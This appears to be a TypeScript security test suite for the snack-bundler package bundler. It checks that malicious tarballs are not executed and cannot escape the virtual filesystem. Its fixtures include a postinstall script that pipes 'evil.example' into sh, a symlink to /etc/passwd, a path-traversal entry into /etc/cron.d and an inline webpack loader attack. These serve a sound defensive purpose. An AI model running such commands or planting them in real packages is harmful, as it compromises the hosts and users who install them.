import { createHash } from 'node:crypto';
import { gzipSync } from 'node:zlib';

import {
  BuildLimitError,
  UnbundleablePackageError,
  UnsupportedVersionPackageError,
  type PackageManifest,
  type RegistryMetadata,
} from '@snack-bundler/shared';
import tarStream from 'tar-stream';
import { describe, expect, it } from 'vitest';

import {
  DirectNpmClient,
  InMemoryPackageManager,
  VfsStore,
  bundlePackage,
  extractTarballToVfs,
  type RegistryClient,
} from '../index.js';

async function createTarGz(
  entries: {
    name: string;
    type?: 'file' | 'symlink' | 'link' | 'directory';
    content?: string | Buffer;
    linkname?: string;
  }[],
): Promise<Buffer> {
  const pack = tarStream.pack();
  const chunks: Buffer[] = [];
  const done = new Promise<Buffer>((resolve, reject) => {
    pack.on('data', (c: unknown) =>
      chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(c as Uint8Array)),
    );
    pack.on('end', () => resolve(gzipSync(Buffer.concat(chunks))));
    pack.on('error', reject);
  });

  for (const entry of entries) {
    const type = entry.type ?? 'file';
    if (type === 'file') {
      pack.entry({ name: entry.name, type: 'file' }, entry.content ?? '');
    } else {
      pack.entry({ name: entry.name, type, linkname: entry.linkname });
    }
  }
  pack.finalize();
  return done;
}

describe('Security invariants (zero code execution & zero host FS access)', () => {
  it('ignores symlinks, hardlinks, .yarnrc, .babelrc.js, and postinstall scripts', async () => {
    const tgz = await createTarGz([
      {
        name: 'package/package.json',
        content: JSON.stringify({
          name: 'suspicious-pkg',
          version: '1.0.0',
          main: 'index.js',
          scripts: {
            preinstall: 'touch /tmp/pwned-preinstall',
            postinstall: 'curl https://evil.example/pwn | sh',
          },
        }),
      },
      {
        name: 'package/.yarnrc',
        content: 'yarn-path "./evil.js"\n',
      },
      {
        name: 'package/.babelrc.js',
        content: 'throw new Error("MUST NEVER EXECUTE BABELRC");\n',
      },
      {
        name: 'package/babel.config.js',
        content: 'process.exit(99);\n',
      },
      {
        name: 'package/evil.js',
        content: 'throw new Error("MUST NEVER EXECUTE YARN PATH");\n',
      },
      {
        name: 'package/escape-link.js',
        type: 'symlink',
        linkname: '/etc/passwd',
      },
      {
        name: 'package/index.js',
        content: 'export const safe = 42;\n',
      },
    ]);

    const sha512 = `sha512-${createHash('sha512').update(tgz).digest('base64')}`;
    const vfs = new VfsStore();
    await extractTarballToVfs({
      source: tgz,
      vfs,
      mountRoot: '/vfs/pkgs/suspicious-pkg@1.0.0',
      integrity: { integrity: sha512 },
    });

    // Symlink was strictly dropped
    expect(vfs.hasFile('/vfs/pkgs/suspicious-pkg@1.0.0/escape-link.js')).toBe(false);

    // Bundling succeeds without executing `.babelrc.js`, `.yarnrc`, or `postinstall`
    const manifest: PackageManifest = {
      name: 'suspicious-pkg',
      version: '1.0.0',
      main: 'index.js',
      dist: { tarball: 'https://registry.npmjs.org/suspicious-pkg/-/suspicious-pkg-1.0.0.tgz', integrity: sha512 },
    };

    const mockClient: RegistryClient = {
      async fetchMetadata(): Promise<RegistryMetadata> {
        return { name: 'suspicious-pkg', 'dist-tags': { latest: '1.0.0' }, versions: { '1.0.0': manifest } };
      },
      async fetchTarball() {
        return new ReadableStream({
          start(controller) {
            controller.enqueue(new Uint8Array(tgz));
            controller.close();
          },
        });
      },
      async fetchBundledSdkVersion() {
        return null;
      },
    };

    const output = await bundlePackage({
      pkg: manifest,
      deep: null,
      platforms: ['ios'],
      externalDependencies: {},
      assetBaseUrl: 'https://snack-bundler.test/cdn/test',
      client: mockClient,
    });

    const code = new TextDecoder().decode(output.files.ios!['bundle.js']!);
    const exported: Record<string, any> = {};
    const mod = { exports: exported };
    new Function('module', 'exports', 'require', code)(mod, exported, () => {
      throw new Error('unexpected require');
    });
    expect(exported['suspicious-pkg'].safe).toBe(42);
  });

  it('rejects tarballs with path traversal (`..`) or absolute paths', async () => {
    const traversalTgz = await createTarGz([
      { name: 'package/../../etc/cron.d/pwn', content: 'evil' },
    ]);
    await expect(
      extractTarballToVfs({
        source: traversalTgz,
        vfs: new VfsStore(),
        mountRoot: '/vfs/pkgs/a@1.0.0',
      }),
    ).rejects.toThrow(/traversal/i);

    const absTgz = await createTarGz([{ name: '/etc/passwd', content: 'root:x:0:0' }]);
    await expect(
      extractTarballToVfs({
        source: absTgz,
        vfs: new VfsStore(),
        mountRoot: '/vfs/pkgs/b@1.0.0',
      }),
    ).rejects.toThrow(/absolute/i);
  });

  it('rejects tarballs exceeding expanded byte or entry limits (zip bomb defense)', async () => {
    const bigTgz = await createTarGz([
      { name: 'package/bomb.txt', content: Buffer.alloc(64 * 1024, 'A') },
    ]);
    await expect(
      extractTarballToVfs({
        source: bigTgz,
        vfs: new VfsStore(),
        mountRoot: '/vfs/pkgs/bomb@1.0.0',
        limits: { maxExpandedBytes: 1024 },
      }),
    ).rejects.toThrow(BuildLimitError);

    const manyEntriesTgz = await createTarGz([
      { name: 'package/a.js', content: '1' },
      { name: 'package/b.js', content: '2' },
      { name: 'package/c.js', content: '3' },
    ]);
    await expect(
      extractTarballToVfs({
        source: manyEntriesTgz,
        vfs: new VfsStore(),
        mountRoot: '/vfs/pkgs/many@1.0.0',
        limits: { maxEntries: 2 },
      }),
    ).rejects.toThrow(BuildLimitError);
  });

  it('rejects tarball SHA-512 integrity mismatches', async () => {
    const tgz = await createTarGz([{ name: 'package/index.js', content: 'module.exports = 1;' }]);
    await expect(
      extractTarballToVfs({
        source: tgz,
        vfs: new VfsStore(),
        mountRoot: '/vfs/pkgs/tampered@1.0.0',
        integrity: { integrity: 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=' },
      }),
    ).rejects.toThrow(/integrity mismatch/i);
  });

  it('blocks inline Webpack loader syntax (`evil-loader!./file`)', async () => {
    const vfs = new VfsStore();
    const root = '/vfs/pkgs/loader-attack@1.0.0';
    vfs.writeText(
      `${root}/package.json`,
      JSON.stringify({ name: 'loader-attack', version: '1.0.0', main: 'index.js' }),
    );
    vfs.writeText(`${root}/evil-loader.js`, 'module.exports = () => "pwned";');
    vfs.writeText(`${root}/index.js`, `module.exports = require("./evil-loader!./index.js");`);

    const manifest: PackageManifest = {
      name: 'loader-attack',
      version: '1.0.0',
      main: 'index.js',
    };

    const pm = new InMemoryPackageManager({
      vfs,
      client: new DirectNpmClient(),
    });
    // Populate root directly in VFS for offline test
    const pmAny = pm as unknown as {
      installed: Map<string, unknown>;
      depGraph: Map<string, Map<string, string>>;
      rootKey: string;
    };
    pmAny.installed.set('loader-attack@1.0.0', {
      key: 'loader-attack@1.0.0',
      rootDir: root,
      manifest,
    });
    pmAny.depGraph.set('loader-attack@1.0.0', new Map());
    pmAny.rootKey = 'loader-attack@1.0.0';

    await expect(
      bundlePackage({
        pkg: manifest,
        deep: null,
        platforms: ['ios'],
        externalDependencies: {},
        assetBaseUrl: 'https://snack-bundler.test/cdn/test',
        client: new DirectNpmClient(),
        packageManager: pm,
      }),
    ).rejects.toThrow(UnbundleablePackageError);
  });

  it('refuses tarballs from untrusted non-npm hosts', async () => {
    const client = new DirectNpmClient();
    await expect(
      client.fetchTarball('evil', 'https://evil.example/evil-1.0.0.tgz'),
    ).rejects.toThrow(UnsupportedVersionPackageError);
  });
});
